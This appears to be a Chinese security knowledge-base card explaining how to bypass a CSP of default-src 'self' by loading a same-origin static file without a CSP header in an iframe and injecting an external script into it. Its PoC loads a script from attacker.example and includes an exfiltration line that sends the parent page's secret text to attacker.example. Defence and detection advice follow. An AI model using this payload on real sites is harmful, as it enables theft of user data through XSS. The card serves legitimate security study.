---
id: web-generic-xss-csp-self-iframe-static-resource-no-csp-script-inject
title: CSP default-src 'self' 绕过：iframe 加载同源无 CSP 头的静态资源（robots.txt/favicon/css/js/图片），浏览器将其渲染为 HTML 文档后注入外链 script
type: scenario
domain: web
path: web/generic/xss
technique: csp-self-iframe-static-resource-no-csp-script-inject
tags:
- xss
- csp
- csp-bypass
- iframe
- same-origin
- static-resource
- script-inject
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1454
  verified_at: '2026-12-21T04:51:47+08:00'
  notes: 已对照原文及图 01/02/03/04/05 核对：default-src 'self' 'unsafe-inline' 下 eval 与外域脚本被拦；iframe 指向同源无 CSP 头静态资源（bootstrap.min.css/favicon/robots.txt）被浏览器包装成 HTML 文档，向 frames[0].document.head 注入外链 script 执行；控制台 CSP 报错与 favicon HTML 包装与截图一致，原文外链域名已匿名。
url: /docs/web/generic/xss/web-generic-xss-csp-self-iframe-static-resource-no-csp-script-inject/
draft: false
kb_aliases:
- 同源无 CSP 头资源 iframe 绕过 CSP
- CSP 按响应头生效
- iframe 静态文件当 HTML 文档
- frames[0].document.head.appendChild(script)
- bootstrap.min.css iframe script 注入
- CSP self iframe bypass
---

## 一句话结论

受 CSP 保护的主页面（如 `default-src 'self' 'unsafe-inline'`，eval 与外域脚本均被拦）存在 HTML 注入点时，可创建 iframe 指向同源但不带 CSP 响应头的资源（robots.txt、favicon.ico、sitemap.xml、css/js、jpg 等）；浏览器会把非 HTML 内容包装成 HTML 文档在 iframe 中渲染，父页（同源）随即向该 iframe 的 `document.head/body` 追加外链 `<script src=//attacker/x.js>`，脚本在无 CSP 的同源 iframe 文档中执行，可读 `parent`/`top` 的 DOM 把敏感数据外带。

## 原理

- **CSP 随响应走**：CSP 是文档级响应头（原文：控制资源的策略被嵌入在资源本身中），“除非明确允许，否则禁止”。示例策略 `default-src 'self' 'unsafe-inline'` 下：`unsafe-eval` 未允许，`eval`/`new Function` 等被拦（控制台 `Refused to evaluate a string as JavaScript ... 'unsafe-eval' is not an allowed source`）；`script-src` 未显式设置、回落到 `default-src 'self'`，外域脚本被拦（`Refused to load the script 'http://attacker/...' because it violates ... 'default-src 'self' 'unsafe-inline'`）。
- **同源静态资源通常无 CSP 头**：robots.txt、favicon.ico、sitemap.xml、css/js、图片等由 Web 服务器直接返回，应用层加在动态页面上的 CSP 头不会出现在这些响应里。
- **浏览器把非 HTML 资源渲染为 HTML 文档**：现代浏览器在标签页或 iframe（iframe 也是浏览器窗口）打开文本/图片等资源时，会自动把内容包进 HTML 页面（设置背景、居中、包 `<img>`/`<pre>` 等）。如打开 `/favicon.ico` 得到 `<html><head><meta name="viewport" ...></head><body style="margin: 0px; background: #0e0e0e;"><img style="-webkit-user-select: none;" src=".../favicon.ico"></body></html>`；iframe 打开 `/css/bootstrap.min.css` 则被当作文本渲染成一份 HTML 文档。
- **为什么能绕过**：iframe 里的这份文档对应的是“无 CSP 头的资源”，自身没有 CSP；且它与父页同源，同源策略允许父页脚本访问 `frames[0].document` 并往里面 append `<script>`。外链脚本的加载受 iframe 文档策略约束（没有 CSP），于是不受父页 `default-src 'self'` 限制；脚本执行上下文同源于父页，能直接读父窗口数据。
- **启动方式**：注入点本身只需能执行 JS/HTML（如反射型 XSS 参数进入页面 HTML 上下文），CSP 只能约束后续资源加载，不能撤销已注入的 iframe 创建代码。原文演示：`frame.src="/css/bootstrap.min.css"` 后在控制台用 `window.frames[0].document.head.innerHTML="Wow!"` 改写其文档并 `appendChild(script)` 成功注入。

## 触发条件

- 主页面存在 CSP（禁止外域脚本/内联 eval 等）但仍有一个 HTML/JS 注入点（反射/存储/DOM XSS 均可）。
- 同源存在不带 CSP 响应头的资源：robots.txt、favicon.ico、sitemap.xml、css/js、jpg 等（常见，静态文件由 nginx 等直接返回）。
- 浏览器把非 HTML 资源包装成 HTML 文档渲染（原文所述现代浏览器行为；iframe 同样）。
- iframe 未被 `frame-ancestors`/`X-Frame-Options` 阻止同源嵌入（默认 CSP 未限制 frame-src 时 self 可嵌入）。

## 利用步骤

1. 确认主页面 CSP 拦截 `eval`/外域脚本（控制台可见 CSP 报错），并确定注入点。
2. 选一个同源、不带 CSP 头的静态资源路径（robots.txt / favicon.ico / css / js / 图片）。
3. 注入代码创建 iframe 指向该资源并 append 到 body。
4. 在 `onload` 里创建 `<script src="//attacker.example/csp.js">`，`appendChild` 到 `iframe.contentWindow.document.body`（或 `window.frames[0].document.head`）。
5. 外链脚本在 iframe 文档执行，经 `parent`/`top` 读取父页保密元素并外带（`new Image`/`fetch`/`location`）。

## PoC

```javascript
// 注入点内联代码（原文 PoC 等价形式，域名已替换为占位符）
f = document.createElement("iframe");
f.id = "pwn";
f.src = "/robots.txt";                 // 同源无 CSP 头资源；也可换 /favicon.ico、/css/bootstrap.min.css 等
f.onload = () => {
  x = document.createElement('script');
  x.src = '//attacker.example/csp.js'; // 外链脚本落在无 CSP 的 iframe 文档策略下
  pwn.contentWindow.document.body.appendChild(x);
};
document.body.appendChild(f);
```

```javascript
// //attacker.example/csp.js 内容示意：iframe 与父页同源，直接读父页数据
alert(location.origin + " " + top.secret.textContent);
new Image().src = "//attacker.example/leak?d=" + encodeURIComponent(top.secret.textContent);
```

## 变体与关联

- **变体（没有静态资源可用 / 200 响应都带 X-Frame-Options: Deny）**：强制服务器返回 400/414 错误页，错误页同样不带 CSP/XFO，见 [[web-generic-xss-xfo-csp-missing-error-response-force-iframe-400-414-cookie]]。
- **关联（同源无保护文档的另一种用法）**：[[web-generic-xss-csp-same-origin-iframe-no-csp-dom-read]]——那里是已有一个“无 CSP 且存在 XSS 的页面 B”去 iframe 嵌入带 CSP 的敏感页 A 读 A 的 DOM；本卡是页面自身受 CSP 保护时，用同源无 CSP 头资源（静态文件）自造一个无 CSP 的同源文档并注入脚本读父页。
- **关联（CSP self 其它绕过）**：[[web-generic-xss-csp-self-uploaded-js-same-origin-script]]（上传同源 JS）、[[web-generic-xss-csp-self-error-page-script-src-srcdoc]]（错误页回显路径当 JS 源 + srcdoc）。
- **关联（外带）**：原文末尾提到 RTCPeerConnection 经 DNS 请求外带数据不受 `default-src 'self'` 防御，见 [[web-generic-xss-dns-prefetch-csp-cookie-dns-exfil]]。
- **边界**：iframe 若被 sandbox 去掉 `allow-same-origin` 则降为不透明源，脚本读不到父页也不能读 Cookie；若静态资源响应也统一带严格 CSP（且无 unsafe-inline/外域），该路径失效；跨源 iframe 无法读写其 document。

## 检测与防御

- **防御（原文建议）**：CSP 头出现在所有页面上（含静态资源、错误页等一切响应）；配置尽量收紧，可从 `Content-Security-Policy-Report-Only: default-src 'none'` 起步再逐步放行；必须用 `unsafe-inline` 时改用 nonce 或 hash-source。
- **补充**：对同源所有响应（含静态资源）统一下发 CSP；iframe 加 sandbox（不含 `allow-same-origin`）；敏感页面加 `frame-ancestors` 限制；敏感数据不直接渲染进 DOM；Cookie 加 HttpOnly/SameSite。
- **检测**：CSP 违规报告（拦截 eval/外域脚本后紧跟对静态资源的 iframe 请求）；异常创建指向 robots.txt/favicon.ico/css/js 的 iframe 并从其 document 追加外链 script；配置审计找出缺少 CSP 头的同源响应。
